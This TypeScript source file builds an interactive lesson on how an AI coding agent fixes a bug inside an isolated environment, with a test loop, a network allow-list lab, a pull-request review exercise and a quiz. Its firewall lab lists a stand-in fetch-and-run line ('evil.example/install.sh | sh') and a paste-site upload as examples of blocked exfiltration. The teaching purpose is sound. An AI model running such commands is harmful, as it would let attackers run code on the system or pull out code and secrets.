import { aiPage } from "../kit/page";
import { h, heroCard, stepper, toggles, picker, note } from "../kit/widgets";

/** A17 · Case study: an AI coding agent fixing a bug (GitHub Copilot coding agent). */
export default function () {
  const hero = heroCard("59 minutes", "Maximum running time for a GitHub Actions-based Copilot coding agent session. One branch, one pull request per task, and a human approves.",
    h("div.ai-nodes", {}, ...["Task", "Own room", "Read + plan", "Edit + test", "Fence", "Pull request", "Human"].map((s, i) => h("div.node", {}, `${i + 1}. ${s}`))));

  aiPage({
    id: "a17",
    title: ["How an AI agent fixes a bug ", h("em", {}, "while you sleep")],
    lede: "Act three, put together: tools, a loop, limits and a person. Run the edit-test loop, put a fence around the network, and review the pull request it leaves behind. Facts are from GitHub's docs; the bug is an example.",
    hero,
    labs: [
      { id: "loop", title: "Edit, test, repeat", scene: "s06", colour: "ram", lede: "Two tests fail. The agent edits, runs the tests, reads the result, and goes again.", mount: loopLab },
      { id: "fence", title: "A fence around the network", scene: "s07", colour: "bad", lede: "Its environment follows firewall allow lists. Which requests get out?", mount: fenceLab },
      { id: "review", title: "Slide it under the door", scene: "s09", colour: "good", lede: "The agent's work arrives as a pull request. You're the reviewer.", mount: reviewLab },
    ],
    quiz: {
      lede: "Asked to design a coding agent? Five questions on the skeleton.",
      items: [
        { q: "Where does each task run?", options: ["On the developer's laptop", "In an ephemeral, isolated environment with a fresh checkout", "On the production server", "Inside the model"], answer: 1, why: "Its own room: nothing it does there touches your machine or production." },
        { q: "What does the agent loop through?", options: ["Search, edit and test tools, with step and time limits", "Only edits", "Deploys", "User chats"], answer: 0, why: "The same agent loop as A13, with code tools and hard limits." },
        { q: "How is network access controlled?", options: ["It isn't", "Egress restricted to an allow list; secrets not exposed to the agent", "By asking the model", "Only at night"], answer: 1, why: "It can only reach the addresses the repository or organization allows." },
        { q: "What's the output?", options: ["A direct push to main", "A pull request on a separate branch, subject to branch protection and review", "An email", "A deploy"], answer: 1, why: "One branch at a time, one pull request per task." },
        { q: "What does the session log replace?", options: ["Your review and testing", "Nothing: GitHub's docs say logs don't replace your own review and testing", "Branch protection", "The tests"], answer: 1, why: "The log shows the work and tools used. A human still approves." },
      ],
    },
    closing: "A safe coding agent works in a sealed room, and slides its work under the door for a human to approve.",
  });
}

function loopLab(bench: HTMLElement) {
  stepper(bench, {
    nodes: ["Read issue", "Search code", "Edit", "Run tests", "Read results", "Open PR"],
    steps: [
      { at: 0, say: "The task starts from GitHub: an issue assigned to the agent. (Example: discount codes applied twice at checkout.)", log: "issue #412: discount applied twice (example)" },
      { at: 1, say: "In a fresh copy of the code, it searches and reads to plan.", log: "search \"applyDiscount\" → cart.ts, checkout.ts" },
      { at: 3, say: "It runs the tests first, to see the failure for itself.", log: "npm test → 2 failing", bad: true },
      { at: 2, say: "It edits.", log: "edit checkout.ts: remove second applyDiscount call" },
      { at: 3, say: "Tests again.", log: "npm test → 1 failing", bad: true },
      { at: 4, say: "It reads the failure and adapts, the same loop as A13.", log: "fail: cart total not rounded" },
      { at: 2, say: "Another edit.", log: "edit cart.ts: round after discount" },
      { at: 3, say: "All green.", log: "npm test → all passing ✓" },
      { at: 5, say: "It pushes its branch and opens one pull request. It can't merge it.", log: "branch copilot/fix-412 → pull request #413" },
    ],
    take: "The tests are the agent's eyes. The loop stops when they pass, or when the time limit hits.",
  });
  bench.append(note("Example issue, files and test counts."));
}

function fenceLab(bench: HTMLElement) {
  toggles(bench, {
    intro: "Four requests the agent's environment tries to make.",
    opts: [{ id: "f-on", label: "Firewall allow list on (package registry and GitHub only)", on: true }, { id: "f-sec", label: "Keep production secrets out of the agent's environment", on: true }],
    button: "Run the requests",
    run: (on) => {
      const A = on["f-on"];
      const L = [
        "GET registry.npmjs.org/lodash           " + "✓ allowed",
        "GET github.com/…/docs                    " + "✓ allowed",
        "POST paste-site.example/upload           " + (A ? "✗ blocked by allow list" : "✓ sent (with what?)"),
        "GET evil.example/install.sh | sh         " + (A ? "✗ blocked by allow list" : "✓ downloaded and run"),
        "",
        on["f-sec"] ? "env: no production secrets to leak" : "env: PROD_DB_PASSWORD present ✗",
      ];
      const ok = A && on["f-sec"];
      return { ok, lines: L, verdict: ok ? "It can install packages and read docs. It can't send code or secrets anywhere else." : "A fooled or buggy agent with open network access and real secrets is a leak waiting for a reason." };
    },
    take: "Restrict egress to an allow list, and keep secrets out of reach.",
  });
  bench.append(note("Domains are examples, except the npm registry and GitHub."));
}

function reviewLab(bench: HTMLElement) {
  picker(bench, {
    items: [
      { q: "PR #413: all tests pass, the session log looks tidy. Merge without reading the diff?", options: [
        { t: "Yes, the tests pass", ok: false, why: "GitHub's own docs: the logs don't replace your own review and testing." },
        { t: "No: read the change, the tests and the log", ok: true, why: "The agent proposes. A human approves." }] },
      { q: "The agent wants to push straight to main to save time.", options: [
        { t: "Branch protection and rulesets stop it", ok: true, why: "It works on its own branch and opens a pull request. Rulesets can prevent it doing anything else." },
        { t: "Allow it for small fixes", ok: false, why: "The point of the door is that every change passes a person." }] },
      { q: "A session has been running for 59 minutes.", options: [
        { t: "It ends; the limit can't be extended", ok: true, why: "Hard limits, just like A13's brakes." },
        { t: "It keeps going until done", ok: false, why: "Actions-based sessions have a fixed 59-minute maximum." }] },
      { q: "The agent is started by someone without write access to the repo.", options: [
        { t: "It runs read-only", ok: true, why: "Without write access, a session is read-only (GitHub docs)." },
        { t: "It gets write access anyway", ok: false, why: "GitHub's docs say such a session is read-only." }] },
    ],
    take: "Sealed room, fenced network, its own branch, and a human at the door.",
  });
}
